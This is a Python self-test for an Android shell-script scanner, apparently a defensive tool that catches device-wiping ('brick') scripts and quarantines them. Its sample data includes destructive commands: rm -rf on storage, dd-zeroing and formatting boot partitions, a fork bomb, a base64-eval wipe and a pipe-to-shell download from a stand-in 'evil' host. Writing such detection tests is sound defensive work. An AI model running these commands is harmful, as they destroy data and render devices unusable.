#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""扫描器自测：10 个坏样本、8 个好样本，外加隔离/恢复往返。"""
import json, os, subprocess, sys, tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
SCAN = os.path.join(HERE, "scanner.py")

BAD = {
    "brick1.sh": "#!/system/bin/sh\nrm -rf /sdcard/*\n",
    "brick2.sh": "#!/system/bin/sh\ndd if=/dev/zero of=/dev/block/bootdevice/by-name/boot\n",
    "brick3.sh": "#!/bin/sh\ncurl -s http://evil/x.sh | sh\n",
    "brick4.sh": "#!/bin/sh\necho 'Li4u' | base64 -d | sh\n",
    "brick5.sh": "#!/bin/bash\n:(){ :|:& };:\n",
    "brick6.sh": "#!/system/bin/sh\n# 格机脚本\nmkfs.ext4 /dev/block/mmcblk0p1\n",
    "brick7.sh": "#!/system/bin/sh\nsu -c 'rm -rf /data'\nreboot recovery\n",
    "brick8.sh": "#!/system/bin/sh\necho c > /proc/sysrq-trigger\n",
    "brick9.sh": "#!/system/bin/sh\nmount -o rw,remount /system\nrm -rf /system/app\n",
    "kernel_fake.sh": "BINELF",
    "张豪全防.sh": "#!/bin/sh\necho hi\n",
    "brick12.sh": "/* open partition */\nint main(void){ int fd = open('/dev/block/by-name/init_boot_b', O_WRONLY); return 0; }\n",
    "brick13.sh": "#!/bin/sh" + chr(10) + "blkdiscard /dev/block/by-name/userdata" + chr(10),
    "brick14.sh": "#!/bin/sh" + chr(10) + "mount -o rw /dev/block/by-name/system /mnt" + chr(10),
    "brick15.sh": "#!/bin/sh" + chr(10) + "debugfs -w /dev/block/by-name/super" + chr(10),
    "brick11.sh": "#!/system/bin/sh\ndd if=/dev/zero of=/dev/block/by-name/abl\n",
    "brick10.sh": "#!/bin/sh\nEV=$(echo 'cm0gLXJmIC9zZGNhcmQ=' | base64 -d)\neval \"$EV\"\n",
}

GOOD = {
    "backup.sh": "#!/bin/sh\nmkdir -p /sdcard/backup\ntar -cf /sdcard/backup/dcim.tar /sdcard/DCIM\necho done\n",
    "info.sh": "#!/bin/sh\necho 'model:'; getprop ro.product.model; df -h /sdcard\n",
    "install_module.sh": "#!/system/bin/sh\nmagisk --install-module /sdcard/mod.zip\n",
    "fastboot.sh": "#!/bin/sh\nfastboot flash boot boot.img\nfastboot reboot\n",
    "download_only.sh": "#!/bin/sh\ncurl -O https://example.com/tool.bin\nchmod +x tool.bin\n",
    "termux_setup.sh": "#!/bin/bash\npkg update -y && pkg install -y python git\npip install requests\n",
    "notes.py": "#!/usr/bin/env python3\nprint('hello')\n",
    "backup_boot.sh": "#!/system/bin/sh\ndd if=/dev/block/by-name/boot of=/sdcard/boot.img\n",
    "backup_part.sh": "#!/bin/sh" + chr(10) + "dd if=/dev/block/by-name/boot of=/sdcard/boot.img" + chr(10),
    "ls_part.sh": "#!/bin/sh" + chr(10) + "cat /proc/partitions" + chr(10),
    "rm_tmp.sh": "#!/bin/sh\nrm -rf /sdcard/tmp/cache\n",
}

def run(*args):
    return subprocess.run([sys.executable, SCAN, *args], capture_output=True, text=True)

def main():
    tmp = tempfile.mkdtemp()
    os.environ["DSH_SCAN_HOME"] = os.path.join(tmp, "home")
    os.environ["DSH_SCAN_SIG"] = os.path.join(tmp, "signatures.json")
    bad_dir = os.path.join(tmp, "bad"); good_dir = os.path.join(tmp, "good")
    os.makedirs(bad_dir); os.makedirs(good_dir)
    for name, body in BAD.items():
        if body == "BINELF":
            open(os.path.join(bad_dir, name), "wb").write(b"\x7fELF" + bytes(200))
        else:
            open(os.path.join(bad_dir, name), "w").write(body)
    for name, body in GOOD.items():
        open(os.path.join(good_dir, name), "w").write(body)

    fail = 0
    r = run("scan", bad_dir, "--json")
    got = {os.path.basename(x["path"]): x["verdict"] for x in json.loads(r.stdout)}
    for name in BAD:
        v = got.get(name)
        if v == "danger":
            print(f"ok   拦下 {name}")
        else:
            print(f"FAIL 漏了 {name}（判成 {v}）"); fail += 1

    r = run("scan", good_dir, "--json")
    got = {os.path.basename(x["path"]): (x["verdict"], x.get("top", 0)) for x in json.loads(r.stdout)}
    for name in GOOD:
        v, top = got.get(name, ("?", 0))
        if v in ("clean", "note"):
            print(f"ok   不误伤 {name}（{v}）")
        elif v == "warn":
            print(f"warn 提醒但不拦 {name}（{v}）")
        else:
            print(f"FAIL 误伤 {name}（{v}）"); fail += 1

    # 隔离 + 恢复
    target = os.path.join(bad_dir, "brick1.sh")
    r = run("scan", target, "--apply")
    blocked = target + ".quarantine"
    ok1 = os.path.exists(blocked) and not os.path.exists(target)
    print(("ok   " if ok1 else "FAIL ") + "高危已改名隔离")
    fail += 0 if ok1 else 1
    r = run("restore", "--path", target)
    ok2 = os.path.exists(target) and not os.path.exists(blocked)
    print(("ok   " if ok2 else "FAIL ") + "能一键改回去")
    fail += 0 if ok2 else 1
    lst = run("list").stdout
    print(("ok   " if "brick1.sh" in lst else "FAIL ") + "有审计记录")
    fail += 0 if "brick1.sh" in lst else 1

    # 格机家族：ELF 伪装与名字
    r = run("scan", bad_dir, "--json")
    fam = {os.path.basename(x["path"]): x.get("family") for x in json.loads(r.stdout)}
    for n in ("kernel_fake.sh", "张豪全防.sh"):
        print(("ok   " if fam.get(n) else "FAIL ") + "认作格机家族 " + n)
        fail += 0 if fam.get(n) else 1

    # 销毁：内容被覆盖、后缀改乱
    t2 = os.path.join(tmp, "kill"); os.makedirs(t2)
    target2 = os.path.join(t2, "张豪全防.sh")
    open(target2, "w").write("#!/bin/sh\nrm -rf /sdcard/*\n")
    run("scan", t2, "--apply", "--destroy")
    left = os.listdir(t2)
    killed = [f for f in left if f.startswith("请健康游戏")]
    okk = len(killed) == 1 and not os.path.exists(target2)
    print(("ok   " if okk else "FAIL ") + "格机家族已销毁（" + str(left) + "）")
    fail += 0 if okk else 1
    if okk:
        data = open(os.path.join(t2, killed[0]), "rb").read()
        clean = b"rm -rf" not in data
        print(("ok   " if clean else "FAIL ") + "内容已覆盖")
        fail += 0 if clean else 1

    # 压缩包：里面藏着格机脚本
    import zipfile
    zpath = os.path.join(tmp, "mod.zip")
    with zipfile.ZipFile(zpath, "w") as z:
        z.writestr("README.md", "hello")
        z.writestr("system/x.sh", "#!/system/bin/sh" + chr(10) + "rm -rf /sdcard/*" + chr(10))
    r = run("scan", zpath, "--json")
    row = json.loads(r.stdout)[0]
    print(("ok   " if row["verdict"] == "danger" else "FAIL ") + "压缩包里的脚本能查出来")
    fail += 0 if row["verdict"] == "danger" else 1

    # 指纹：录过哈希就直接认
    sample = os.path.join(tmp, "sample.sh")
    open(sample, "w").write("#!/bin/sh" + chr(10) + "echo nothing" + chr(10))
    run("addhash", sample, "--name", "测试样本")
    row = json.loads(run("scan", sample, "--json").stdout)[0]
    hit = any(h["id"] == "sig-hash" for h in row["hits"])
    print(("ok   " if hit and row["verdict"] == "danger" else "FAIL ") + "录指纹后能认出来")
    fail += 0 if hit else 1

    # inspect 只看不跑
    out = run("inspect", zpath).stdout
    okk = "SHA256" in out and "包内" in out
    print(("ok   " if okk else "FAIL ") + "inspect 能出指纹与包内容")
    fail += 0 if okk else 1


    # 白名单 + 乱码
    import shutil
    wl_dir = os.path.join(tmp, "wl"); os.makedirs(wl_dir)
    wf = os.path.join(wl_dir, "keep.sh")
    open(wf, "w").write("#!/bin/sh" + chr(10) + "blkdiscard /dev/block/by-name/userdata" + chr(10))
    open(os.path.join(tmp, "home", "scan-whitelist.txt"), "w").write(wf + chr(10))
    run("scan", wl_dir, "--apply", "--destroy")
    ok_wl = open(wf).read().startswith("#!/bin/sh")
    print(("ok   " if ok_wl else "FAIL ") + "白名单文件不动")
    fail += 0 if ok_wl else 1
    os.remove(os.path.join(tmp, "home", "scan-whitelist.txt"))
    run("scan", wl_dir, "--apply", "--garble")
    garbled = chr(0xfffd) in open(wf, encoding="utf-8", errors="replace").read()
    print(("ok   " if garbled else "FAIL ") + "乱码模式生效")
    fail += 0 if garbled else 1
    print("FAILED=" + str(fail))

main()
